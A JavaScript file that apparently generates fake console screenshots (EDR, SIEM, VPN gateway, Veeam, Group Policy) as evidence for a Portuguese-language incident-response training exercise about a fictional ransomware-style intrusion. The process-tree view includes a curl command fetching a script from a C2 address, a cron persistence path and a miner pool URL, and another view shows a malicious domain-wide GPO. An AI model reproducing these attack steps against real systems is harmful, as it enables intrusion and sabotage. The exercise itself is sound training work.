'use strict';
// Prints extras: ficam guardados (branch) e o facilitador envia só se o jogador pedir aquela evidência.
// Os dados são os mesmos dos logs; os prints só mudam a forma de enxergar.
const { helpers: { T, R, wrap, table } } = require('./shots');

const box = (x, y, w, h) => R(x, y, w, h, '#151d2e', { stroke: '#2a3756' });
const cmd = (x, y, w, lines) => R(x, y, w, 18 + lines.length * 20, '#0b101b', { stroke: '#2a3756' }) + lines.map((l, i) => T(x + 12, y + 22 + i * 20, l, { mono: true, size: 12, fill: '#a5b4d6' })).join('');

function jenkinsCpu() {
  const pts = [4, 6, 5, 7, 5, 6, 4, 5, 98, 99, 100, 100, 99, 100, 100, 100, 100, 100, 100, 100, 100, 100, 100, 100];
  const X = (i) => 60 + i * 44; const Y = (v) => 330 - v * 2.6;
  let b = box(20, 60, 1060, 330) + T(40, 90, 'CPU utilization % · jenkins-ci01 · últimos 7 dias (média 15 min)', { bold: true });
  [0, 25, 50, 75, 100].forEach((v) => { b += `<line x1="60" x2="1060" y1="${Y(v)}" y2="${Y(v)}" stroke="#243251"/>` + T(30, Y(v) + 4, v + '%', { size: 11, fill: '#8b9bbd' }); });
  b += `<polyline fill="none" stroke="#ef4444" stroke-width="2.5" points="${pts.map((v, i) => `${X(i)},${Y(v)}`).join(' ')}"/>`;
  b += `<line x1="${X(8)}" x2="${X(8)}" y1="110" y2="330" stroke="#fbbf24" stroke-dasharray="4 4"/>` + T(X(8) + 6, 120, 'Início: 29/10 ~09:15', { fill: '#fbbf24', size: 12 });
  b += T(60, 360, '28/10', { size: 11, fill: '#8b9bbd' }) + T(X(8), 360, '29/10', { size: 11, fill: '#8b9bbd' }) + T(X(16), 360, '31/10', { size: 11, fill: '#8b9bbd' }) + T(X(23) - 10, 360, '03/11', { size: 11, fill: '#8b9bbd' });
  b += T(40, 378, 'Chamado NOC aberto em 03/11 13:52 (limiar: 90% por 30 min).', { size: 12, fill: '#8b9bbd' });
  return wrap(1100, 410, 'Monitoramento · Hosts', 'NOC › Linux › jenkins-ci01 › CPU', b);
}

function jenkinsTree() {
  const node = (x, y, n, sub, bad, w = 300) => R(x, y, w, 50, '#17223a', { stroke: bad ? '#ef4444' : '#2a3756', sw: bad ? 2 : 1 }) + T(x + 10, y + 21, n, { bold: true, mono: true, size: 13 }) + T(x + 10, y + 39, sub, { fill: '#8b9bbd', size: 11 });
  const link = (x1, y1, x2, y2) => `<path d="M${x1} ${y1} C${x1 + 30} ${y1} ${x2 - 30} ${y2} ${x2} ${y2}" fill="none" stroke="#3b4a70" stroke-width="1.5"/>`;
  let b = node(24, 150, 'java (jenkins.war)', 'user: jenkins · PID 1184', false, 260) + link(284, 175, 320, 175) + node(320, 150, '/bin/sh -c …', '29/10 09:14:38 · pai: java', true, 260) + link(580, 175, 620, 120) + node(620, 95, 'curl -s http://192.0.2.88:8080/x.sh', 'baixa script do pool/C2', true, 420) + link(580, 175, 620, 230) + node(620, 205, 'bash (x.sh)', 'crontab */10 → /var/tmp/.cache/kworker.sh', true, 420) + link(1040, 230, 1080, 300) + node(780, 300, 'kworker (xmrig renomeado)', 'stratum+tcp://xmr-pool.example.net:3333 · 03/11 13:58', true, 400);
  b += T(24, 80, 'Host: jenkins-ci01 · Política Linux: prevenção desativada', { fill: '#fbbf24', size: 12 }) + T(24, 400, 'Pai do processo: java (jenkins.war), 29/10 09:14.', { fill: '#8b9bbd', size: 12 });
  return wrap(1240, 430, 'Process tree · jenkins-ci01', 'Falcon-like › Investigate › Process timeline', b);
}

function qradar1023() {
  const cols = [{ name: 'Time', w: 150, mono: true }, { name: 'Event name', w: 250 }, { name: 'Username', w: 100 }, { name: 'Source IP', w: 150, mono: true }, { name: 'Geo', w: 80 }, { name: 'Magnitude', w: 120 }];
  const rows = [['Nov 3, 02:14:51', 'NetScaler: TCPCONN (no LOGIN)', 'jsilva', '198.51.100.77', 'NL', { mag: 4 }], ['Nov 3, 02:16:02', 'NetScaler: HTTPREQUEST /vpn/…', 'jsilva', '198.51.100.77', 'NL', { mag: 4 }], ['Nov 3, 02:16:40', 'VPN geo anomaly (impossible travel)', 'jsilva', '198.51.100.77', 'NL', { mag: 4 }]];
  const b = box(16, 56, 1000, 150) + T(32, 82, 'Offense 1023 · VPN geo anomaly', { bold: true, size: 16 }) + T(32, 108, 'Status: CLOSED · Closed by: rule "VPN geo - suppress travelers" · Nov 3, 02:18', { fill: '#fbbf24' }) + T(32, 132, 'Motivo registrado: "Usuário viajante (lista MSP-TRAVEL-2025)". Revisado por analista: não.', { size: 13 }) + T(32, 156, 'Lista MSP-TRAVEL-2025: jsilva incluído em 12/2025.', { fill: '#8b9bbd', size: 13 }) + T(32, 180, 'Fonte de log: NetScaler (syslog) via MSP', { fill: '#8b9bbd', size: 13 })
    + table(16, 226, cols, rows);
  return wrap(1040, 380, 'Offense Summary · 1023', 'QRadar-like › Offenses › 1023', b);
}

function nsSessions() {
  const cols = [{ name: 'Session', w: 80, mono: true }, { name: 'User', w: 90 }, { name: 'Login IP', w: 140, mono: true }, { name: 'Current IP', w: 140, mono: true }, { name: 'Login time', w: 180, mono: true }, { name: 'Last activity', w: 180, mono: true }, { name: 'Bytes', w: 80 }, { name: 'Client', w: 210 }];
  const rows = [['18401', 'agomes', '85.240.17.9', '85.240.17.9', '2026-11-03 08:10:44', '2026-11-03 09:02:11', '48 MB', 'Citrix Secure Access/24.2'], ['18423', 'jsilva', '179.56.112.40', '198.51.100.77', '2026-11-02 18:02:11', '2026-11-04 01:33:52', '1.9 GB', 'Citrix Secure Access/24.2'], ['18430', 'rsouza', '189.30.12.4', '189.30.12.4', '2026-11-03 07:55:02', '2026-11-03 09:02:00', '212 MB', 'Citrix Secure Access/24.2']];
  const b = box(16, 56, 1120, 40) + T(32, 82, 'Gateway › Active sessions (3 de 211 exibidas · filtro: sessões com tráfego nas últimas 48 h)', { bold: true }) + table(16, 112, cols, rows, { rh: 36 });
  return wrap(1160, 270, 'Gateway · Sessions', 'NetScaler-like › Citrix Gateway › Active sessions', b);
}

function anydesk() {
  const cols = [{ name: 'Service', w: 200 }, { name: 'Display name', w: 260 }, { name: 'Path', w: 420, mono: true }, { name: 'Started', w: 200, mono: true }, { name: 'Account', w: 120 }];
  const rows = [['AnyDesk', 'AnyDesk Service', 'C:\\ProgramData\\AnyDesk\\AnyDesk.exe --service', '2026-11-04 01:50:12', 'SYSTEM'], ['CSFalconService', 'CrowdStrike Falcon Sensor', 'C:\\Program Files\\CrowdStrike\\CSFalconService.exe', 'boot', 'SYSTEM'], ['Spooler', 'Print Spooler', 'C:\\Windows\\System32\\spoolsv.exe', 'boot', 'SYSTEM']];
  const b = box(16, 56, 1230, 56) + T(32, 80, 'wks-log-0231 · Installed applications / services (Falcon Discover)', { bold: true }) + T(32, 100, 'AnyDesk não consta no catálogo de software homologado da Logística; configurado com acesso não supervisionado.', { size: 12, fill: '#fbbf24' }) + table(16, 128, cols, rows, { rh: 36 });
  return wrap(1260, 290, 'Host · Applications', 'Falcon-like › Discover › wks-log-0231', b);
}

function adLogons() {
  const cols = [{ name: 'Time', w: 180, mono: true }, { name: 'EventCode', w: 90 }, { name: 'Account', w: 120 }, { name: 'Logon type', w: 110 }, { name: 'Workstation', w: 190, mono: true }, { name: 'Source IP', w: 140, mono: true }, { name: 'Auth', w: 100 }];
  const rows = [['2026-11-05 03:20:11', '4624', 'adm.rcosta', '3', 'DESKTOP-9QX2T1L', '10.20.30.231', 'NTLM'], ['2026-11-05 03:20:14', '4672', 'adm.rcosta', '—', '—', '—', 'Special priv.'], ['2026-11-05 03:41:33', '4624', 'adm.rcosta', '3', 'DESKTOP-9QX2T1L', '10.20.30.231', 'NTLM'], ['2026-11-04 08:12:40', '4624', 'adm.rcosta', '10', 'WKS-TI-0040', '10.20.40.40', 'Kerberos']];
  const b = box(16, 56, 1000, 52) + T(32, 78, 'index=wineventlog host=dc01 EventCode IN (4624,4672) Account_Name=adm.rcosta | sort - _time', { mono: true, size: 12, fill: '#a5b4d6' }) + table(16, 128, cols, rows, { rh: 36 });
  return wrap(1030, 330, 'Search · Events', 'Splunk-like › Search & Reporting › dc01', b);
}

function veeamConsole() {
  const cols = [{ name: 'Job', w: 280 }, { name: 'Type', w: 140 }, { name: 'Last result', w: 160 }, { name: 'Last run', w: 190, mono: true }, { name: 'Repository', w: 240 }];
  const rows = [['Backup-FS01-Diario', 'Backup', 'Deleted by svc_backup', '2026-11-06 01:03:00', '—'], ['Backup-ERP-Diario', 'Backup', 'Deleted by svc_backup', '2026-11-06 01:03:10', '—'], ['Copy-Cloud-Offsite', 'Backup copy', 'Stopped (user)', '2026-11-05 01:52:00', 'veeam-offsite-immutable'], ['Repositório local-01', 'Repository', '0 restore points', '—', '14,8 TB livres de 14,8 TB']];
  const b = box(16, 56, 1100, 52) + T(32, 78, 'Home › Jobs · veeam01', { bold: true }) + T(32, 98, 'Usuário logado: ATLANTICA\\svc_backup (origem 10.20.30.231 · console remoto)', { size: 12, fill: '#fbbf24' }) + table(16, 128, cols, rows, { rh: 40 })
   ;
  return wrap(1140, 370, 'Backup Infrastructure', 'Veeam-like › Console', b);
}

function gpmc() {
  const b = box(16, 56, 380, 400) + T(32, 82, 'Group Policy Management', { bold: true }) + ['Forest: atlantica.local', '  Domains', '    atlantica.local', '      Default Domain Policy', '      Default Domain Controllers Policy', '      Windows Update Policy  ◄', '      GPO-Inventario', '      GPO-Servidores-Hardening'].map((l, i) => T(32, 112 + i * 26, l, { size: 13, fill: i === 5 ? '#fca5a5' : '#d8e0f0', bold: i === 5 })).join('')
    + box(410, 56, 720, 400) + T(430, 82, 'Windows Update Policy · Scope / Details', { bold: true })
    + [['Created', '06/11/2026 02:38:12'], ['Owner', 'adm.rcosta'], ['Linked to', 'atlantica.local (domain root) · Enforced: Yes'], ['Security filtering', 'Authenticated Users (todos os computadores)'], ['Computer config', 'Scheduled Task: "WindowsUpdateSvc" · 07/11/2026 03:00'], ['Action', '\\\\atlantica.local\\SYSVOL\\atlantica.local\\scripts\\upd.exe --all --silent'], ['Change window', 'Nenhum ticket de mudança associado']].map(([k, v], i) => T(430, 120 + i * 40, k, { fill: '#8b9bbd', size: 12 }) + T(430, 138 + i * 40, v, { size: 14, bold: true, fill: i >= 4 ? '#fca5a5' : '#d8e0f0' })).join('');
  return wrap(1150, 480, 'Group Policy Management', 'GPMC › Forest › Domains › atlantica.local', b);
}

function mailGateway() {
  const cols = [{ name: 'Time', w: 150, mono: true }, { name: 'From', w: 260 }, { name: 'Subject', w: 330 }, { name: 'Recipients', w: 90 }, { name: 'Action', w: 160 }];
  const rows = [['Nov 4, 09:12', 'rh-atlantica@portal-folha.example', 'Atualização de dados do holerite', '41', 'Quarantined'], ['Nov 4, 09:14', 'ti-suporte@atlantica-it.example', 'Seu e-mail expira hoje', '38', 'Quarantined'], ['Nov 4, 11:02', 'rh-atlantica@portal-folha.example', 'Atualização de dados do holerite', '3', 'Delivered (3 usuários)']];
  const b = box(16, 56, 1000, 50) + T(32, 78, 'Campanhas de e-mail do dia 04/11 (maior parte em quarentena)', { size: 12, fill: '#fbbf24' }) + table(16, 120, cols, rows, { rh: 36 }) + T(32, 280, 'Cliques registrados: 1 (financeiro), tratado pelo MSP.', { size: 12, fill: '#8b9bbd' });
  return wrap(1030, 320, 'Message trace', 'Email gateway › Campanhas', b);
}

const shots = [
  ['d1-shot-jenkins-cpu', 1, 'Monitoramento (print)', 'Print: CPU do jenkins-ci01 (7 dias)', 'clue-a', jenkinsCpu],
  ['d1-shot-jenkins-tree', 1, 'CrowdStrike Falcon (print)', 'Print: árvore de processos do jenkins-ci01', 'clue-a', jenkinsTree],
  ['d2-shot-qradar-1023', 2, 'IBM QRadar (print)', 'Print: detalhe da offense 1023 (VPN geo anomaly)', 'clue-b', qradar1023],
  ['d2-shot-ns-sessions', 2, 'NetScaler (print)', 'Print: sessões ativas do Gateway', 'core', nsSessions],
  ['d2-shot-anydesk', 2, 'CrowdStrike Falcon (print)', 'Print: aplicações e serviços de wks-log-0231', 'core', anydesk],
  ['d2-shot-mail', 2, 'Gateway de e-mail (print)', 'Print: campanha de phishing do dia 04/11', 'noise', mailGateway],
  ['d3-shot-ad-logons', 3, 'Splunk (print)', 'Print: logons de adm.rcosta no dc01', 'core', adLogons],
  ['d4-shot-veeam', 4, 'Veeam (print)', 'Print: console do Veeam em 06/11', 'core', veeamConsole],
  ['d4-shot-gpo', 4, 'Group Policy (print)', 'Print: GPO "Windows Update Policy"', 'core', gpmc],
];
module.exports = { docs: shots.map(([id, day, source, title, tag, fn]) => ({ id, day, type: 'image', source, title, tag, adminOnly: false, branch: true, extra: true, body: fn() })) };
